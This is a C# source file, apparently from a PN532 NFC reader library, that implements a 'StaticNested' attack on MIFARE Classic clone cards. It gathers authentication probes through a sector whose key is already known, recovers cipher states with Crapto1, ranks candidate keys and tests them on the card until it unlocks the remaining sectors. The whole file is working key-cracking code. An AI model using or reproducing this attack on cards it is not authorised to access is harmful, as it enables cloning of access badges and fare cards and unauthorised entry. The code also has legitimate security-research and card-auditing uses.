using Crapto1Sharp;
using PN532.Contracts;
using PN532.Core.Cards;

namespace PN532.Modules.Reader;

/// <summary>Offline StaticNested recovery for MIFARE Classic clones with fixed/deterministic nonces.</summary>
internal static class StaticNestedAttack
{
    public static IReadOnlyList<ulong> RecoverCandidates(
        uint uid32,
        uint fixedNt,
        IReadOnlyList<NestedAttack.NestedProbe> probes,
        CancellationToken cancel = default)
    {
        if (probes.Count == 0)
            return [];

        var counts = new Dictionary<ulong, int>();
        // Static-nonce cards reuse fixedNt directly or advance by a small fixed step.
        (uint Nt, int Weight)[] probeNts =
        [
            (fixedNt, 1),
            (Crypto1.PrngSuccessor(fixedNt, 16), 1),
            (Crypto1.PrngSuccessor(fixedNt, 32), 1),
            (Crypto1.PrngSuccessor(fixedNt, 64), 1),
        ];

        var gate = new object();
        Parallel.ForEach(
            probes,
            new ParallelOptions { CancellationToken = cancel },
            () => new Dictionary<ulong, int>(),
            (probe, _, local) =>
            {
                foreach (var (nt, weight) in probeNts)
                {
                    var ks1 = probe.NtEnc ^ nt;
                    if (!NestedAttack.ValidNonce(nt, probe.NtEnc, ks1, probe.Par0, probe.Par1, probe.Par2))
                        continue;

                    foreach (var state in Crapto1.LfsrRecovery32(ks1, nt ^ uid32))
                    {
                        var rolled = state;
                        Crapto1.LfsrRollbackWord(ref rolled, nt ^ uid32, false);
                        var key = rolled.Lfsr;
                        local[key] = local.TryGetValue(key, out var existing) ? existing + weight : weight;
                    }
                }

                return local;
            },
            local =>
            {
                if (local.Count == 0)
                    return;
                lock (gate)
                {
                    foreach (var (key, c) in local)
                        counts[key] = counts.TryGetValue(key, out var existing) ? existing + c : c;
                }
            });

        return [.. counts.OrderByDescending(kv => kv.Value).Select(kv => kv.Key)];
    }

    public static CardReadResult Run(
        Pn532 chip,
        CardReadResult initial,
        IList<byte[]> knownKeys,
        IProgress<DeviceProgress>? progress,
        CancellationToken cancel)
    {
        var card = initial.Target;
        var uid32 = NestedAttack.ReadBeUInt32(card.Uid.TakeLast(4).ToArray());
        if (!NestedAttack.TryFindKnownSector(initial.Image, out var knownBlock, out var knownKeyB, out var knownKey48))
            return initial;

        var rawNonces = PrngCheck.CollectPlainNonces(chip, knownBlock, knownKeyB, cancel, count: 2);
        var fixedNt = rawNonces.Count > 0 ? rawNonces[0] : (uint?)null;

        var discoveredKeys = new List<byte[]>();
        var recoveredAny = false;
        var done = 0;

        foreach (var sector in initial.IncompleteSectors)
        {
            cancel.ThrowIfCancellationRequested();
            progress?.Report(new(done++, initial.IncompleteSectors.Count, $"StaticNested 破解扇区 {sector}…"));
            var trailerBlock = CardLayout.TrailerBlock(sector);
            var trailer = initial.Image.GetBlock(trailerBlock);

            if (!NestedAttack.HasCompleteKey(trailer.AsSpan(0, 6)))
            {
                var keyA = RecoverKey(chip, card, knownBlock, knownKeyB, knownKey48, trailerBlock, false, uid32, fixedNt, discoveredKeys, cancel);
                if (keyA is not null)
                {
                    discoveredKeys.Add(keyA);
                    recoveredAny = true;
                }
            }

            if (!NestedAttack.HasCompleteKey(trailer.AsSpan(10, 6)))
            {
                var keyB = RecoverKey(chip, card, knownBlock, knownKeyB, knownKey48, trailerBlock, true, uid32, fixedNt, discoveredKeys, cancel);
                if (keyB is not null)
                {
                    discoveredKeys.Add(keyB);
                    recoveredAny = true;
                }
            }
        }

        if (!recoveredAny)
            return initial;

        var refreshed = chip.SelectCard();
        if (refreshed is null)
            return initial with { Problem = "StaticNested 已解出密钥，但卡片已移开。" };

        var prioritized = new List<byte[]>(discoveredKeys.Count + knownKeys.Count);
        prioritized.AddRange(discoveredKeys);
        prioritized.AddRange(knownKeys);
        return new CardReader(chip, refreshed, prioritized, cancel).ReadSectors(initial.Image, initial.IncompleteSectors, progress);
    }

    private static byte[]? RecoverKey(
        Pn532 chip,
        CardTarget card,
        int knownBlock,
        bool knownKeyB,
        ulong knownKey48,
        int targetBlock,
        bool targetKeyB,
        uint uid32,
        uint? fixedNt,
        IReadOnlyList<byte[]> discoveredKeys,
        CancellationToken cancel)
    {
        foreach (var key in discoveredKeys)
        {
            cancel.ThrowIfCancellationRequested();
            if (chip.SelectCard() is not null && chip.Authenticate(targetBlock, targetKeyB, key, card))
                return key;
        }

        var probes = new List<NestedAttack.NestedProbe>(2);
        for (var i = 0; i < 2; i++)
        {
            cancel.ThrowIfCancellationRequested();
            if (chip.SelectCard() is null)
                return null;
            probes.Add(NestedAttack.CollectProbe(chip, knownBlock, knownKeyB, knownKey48, targetBlock, targetKeyB, uid32));
        }

        var nt = fixedNt ?? probes[0].NtRef;
        var candidates = RecoverCandidates(uid32, nt, probes, cancel);

        foreach (var candidate in candidates.Take(512))
        {
            cancel.ThrowIfCancellationRequested();
            var keyBytes = NestedAttack.KeyToBytes(candidate);
            if (chip.SelectCard() is null)
                return null;
            if (chip.Authenticate(targetBlock, targetKeyB, keyBytes, card))
                return keyBytes;
        }

        return null;
    }
}
